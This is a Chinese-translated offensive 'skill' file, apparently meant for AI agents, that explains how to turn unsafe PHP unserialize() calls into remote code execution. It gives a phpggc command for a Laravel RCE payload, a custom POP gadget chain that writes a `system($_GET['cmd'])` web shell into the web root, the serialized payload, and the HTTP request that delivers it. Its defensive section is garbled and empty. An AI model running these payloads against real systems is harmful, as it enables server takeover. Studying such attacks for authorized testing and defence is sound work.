---
name: php-deserialization-rce
title: PHP 反序列化到 RCE
description: 利用 PHP 对象序列化漏洞（不安全反序列化）。本技能详细说明如何识别 unserialize() 注入点，并使用面向属性编程（POP）链构造恶意序列化对象，以实现远程代码执行（RCE）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [php, deserialization, rce, object-injection, pop-chains, phpgcc, web-vulnerabilities]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/php-deserialization-rce/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# PHP 反序列化到 RCE

## 使用场景
- 在 Web 应用评估中，用户提供的输入被传递给 PHP 的 `unserialize()` 函数时。
- 常见于 base64 编码或 URL 编码的 Cookie、隐藏表单字段，或处理遗留架构的 API 端点中。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：识别汇聚点（Sink）

寻找指示 PHP 序列化对象的模式，例如 `O:4:"User":2:{...}` 这样的前缀
- 在源代码中搜索 `unserialize($_GET['data'])` 或 `unserialize(base64_decode($_COOKIE['session']))`

```php
// 易受攻击的代码示例 $input = $_GET['payload'];
$obj = unserialize($input); // DANGER
```

### 阶段 2：使用 PHPGGC（PHP 通用 Gadget 链）

如果目标使用了已知的框架/库（例如 Laravel、Symfony、Monolog、SwiftMailer），你可以自动生成 POP 链 Payload。

```bash
# phpggc -l # List available gadget chains

# Generate a payload for Laravel/RCE1 to execute 'id' phpggc Laravel/RCE1 system 'id' --base64
```

### 阶段 3：编写自定义 Gadget 链

如果标准的框架 Gadget 不可用，你必须审查源代码中定义了“魔术方法”（例如 `__wakeup()`、`__destruct()`、`__toString()`）的类。

```php
# class Logger {
    public $logFile;
    public $initMsg;

    public function __destruct() {
        file_put_contents($this->logFile, $this->initMsg);
    }
}

// 构造 Payload $payload = new Logger();
$payload->logFile = "/var/www/html/shell.php";
$payload->initMsg = "<?php system($_GET['cmd']); ?>";
echo serialize($payload);
// 输出：O:6:"Logger":2:{s:7:"logFile";s:23:"/var/www/html/shell.php";s:7:"initMsg";s:30:"<?php system($_GET['cmd']); ?>";}
```

### 阶段 4：执行攻击

将序列化 Payload（如有必要进行 URL 编码或 Base64 编码）提交到存在漏洞的端点。

```http
# GET /vulnerable.php?payload=O:6:"Logger":2:{s:7:"logFile";s:23:"/var/www/html/shell.php";s:7:"initMsg";s:30:"<?php system($_GET['cmd']); ?>";} HTTP/1.1
Host: target.app
```
访问 `shell.php?cmd=id`。

#### 决策点 🔀
```mermaid
flowchart TD
    A[Identify unserialize() Sink ] --> B{Dependencies Known? ]}
    B -->|Yes| C[Generate PHPGGC Payload ]
    B -->|No| D[Audit Source for Magic Methods ]
    C --> E[Inject and Execute ]
    D --> E
```


## 🔵 蓝队检测与防御
- **避免对不可信数据使用 unserialize()**：**使用 JSON 编码**：**针对 Gadget Payload 的 WAF 规则**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
PHP 反序列化 RCE —— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[Deserialization of untrusted data](https://owasp.org/www-community/vulnerabilities/Deserialization_of_untrusted_data)
- PHPGGC Tool：[GitHub - ambionics/phpggc](https://github.com/ambionics/phpggc)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/php-deserialization-rce/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
